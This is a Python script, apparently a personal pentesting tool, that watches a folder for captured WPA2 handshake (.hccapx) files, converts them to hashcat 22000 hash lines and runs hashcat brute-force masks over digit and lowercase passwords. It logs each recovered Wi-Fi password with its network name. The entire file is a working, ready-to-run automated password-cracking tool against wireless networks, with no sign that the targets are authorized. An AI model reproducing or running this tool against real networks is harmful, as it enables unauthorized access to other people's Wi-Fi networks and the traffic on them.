"""
Auto WPA2 Handshake Cracker
Watches D:\penetrasyon\hccapx_crack\ for new .hccapx files and cracks them.
"""
import os, sys, struct, binascii, subprocess, time, glob

WATCH_DIR = r"D:\penetrasyon\hccapx_crack"
HASHCAT_DIR = r"D:\penetrasyon\hashcat_dir\hashcat-6.2.6"
HASHCAT_EXE = os.path.join(HASHCAT_DIR, "hashcat.exe")
RESULTS_FILE = os.path.join(WATCH_DIR, "cracked_results.txt")

def hccapx_to_22000(hccapx_path):
    """Convert .hccapx to hashcat 22000 format, return hash line"""
    with open(hccapx_path, 'rb') as f:
        data = f.read()

    if len(data) < 393 or data[:4] != b'HCPX':
        print(f"  [!] Invalid hccapx: {hccapx_path}")
        return None

    offset = 0
    offset += 4  # signature
    offset += 4  # version
    msg_pair = data[offset]; offset += 1
    essid_len = data[offset]; offset += 1
    essid = data[offset:offset+32][:essid_len]; offset += 32
    offset += 1  # keyver
    keymic = data[offset:offset+16]; offset += 16
    mac_ap = data[offset:offset+6]; offset += 6
    nonce_ap = data[offset:offset+32]; offset += 32
    mac_sta = data[offset:offset+6]; offset += 6
    nonce_sta = data[offset:offset+32]; offset += 32
    eapol_len = struct.unpack('<H', data[offset:offset+2])[0]; offset += 2
    eapol = data[offset:offset+eapol_len]

    mic_hex = binascii.hexlify(keymic).decode()
    macap_hex = binascii.hexlify(mac_ap).decode()
    macsta_hex = binascii.hexlify(mac_sta).decode()
    essid_hex = binascii.hexlify(essid).decode()
    nonce_ap_hex = binascii.hexlify(nonce_ap).decode()
    eapol_hex = binascii.hexlify(eapol).decode()

    ssid_name = essid.decode('utf-8', 'ignore')
    hash_line = f"WPA*02*{mic_hex}*{macap_hex}*{macsta_hex}*{essid_hex}*{nonce_ap_hex}*{eapol_hex}*{msg_pair:02x}"

    return hash_line, ssid_name

def crack_hash(hash_line, ssid_name, hash_file):
    """Run hashcat with multiple attack strategies"""

    strategies = [
        # 1. Common passwords + digits (fast)
        {"name": "8-digit brute force", "args": ["-a", "3", "?d?d?d?d?d?d?d?d"]},
        # 2. 9-digit
        {"name": "9-digit brute force", "args": ["-a", "3", "?d?d?d?d?d?d?d?d?d"]},
        # 3. 10-digit (phone numbers)
        {"name": "10-digit brute force", "args": ["-a", "3", "?d?d?d?d?d?d?d?d?d?d"]},
        # 4. Common lowercase 8 chars
        {"name": "8-char lowercase", "args": ["-a", "3", "?l?l?l?l?l?l?l?l"]},
    ]

    for strat in strategies:
        print(f"  [{ssid_name}] Trying: {strat['name']}...")

        cmd = [
            HASHCAT_EXE, "-m", "22000", hash_file,
            "-w", "3", "--quiet",
            *strat["args"]
        ]

        result = subprocess.run(cmd, capture_output=True, text=True, cwd=HASHCAT_DIR, timeout=600)

        # Check potfile for result
        potfile = os.path.join(HASHCAT_DIR, "hashcat.potfile")
        if os.path.exists(potfile):
            with open(potfile, 'r') as f:
                for line in f:
                    if hash_line[:64] in line:
                        password = line.strip().split(':')[-1]
                        return password

    return None

def process_file(hccapx_path):
    """Process a single hccapx file"""
    basename = os.path.basename(hccapx_path)
    print(f"\n{'='*50}")
    print(f"[*] Processing: {basename}")

    result = hccapx_to_22000(hccapx_path)
    if result is None:
        return

    hash_line, ssid_name = result

    # Write hash to temp file
    hash_file = hccapx_path.replace('.hccapx', '.22000')
    with open(hash_file, 'w') as f:
        f.write(hash_line + '\n')

    print(f"  SSID: {ssid_name}")
    start = time.time()

    password = crack_hash(hash_line, ssid_name, hash_file)
    elapsed = time.time() - start

    if password:
        msg = f"[CRACKED] {ssid_name} -> {password}  ({elapsed:.1f}s)"
        print(f"\n  *** {msg} ***\n")

        # Save to results
        with open(RESULTS_FILE, 'a') as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | {ssid_name} | {password} | {basename} | {elapsed:.1f}s\n")

        # Rename to mark as cracked
        done_path = hccapx_path + ".cracked"
        os.rename(hccapx_path, done_path)
    else:
        msg = f"[FAILED] {ssid_name} - not cracked with basic attacks ({elapsed:.1f}s)"
        print(f"\n  {msg}\n")

def main():
    print("=" * 50)
    print("  WPA2 Auto Cracker - RTX 4060")
    print(f"  Watching: {WATCH_DIR}")
    print("=" * 50)

    processed = set()

    # Check if potfile exists and clear old entries
    potfile = os.path.join(HASHCAT_DIR, "hashcat.potfile")

    while True:
        files = glob.glob(os.path.join(WATCH_DIR, "*.hccapx"))

        for f in files:
            if f not in processed:
                process_file(f)
                processed.add(f)

        # Wait and check again
        time.sleep(2)

if __name__ == "__main__":
    main()
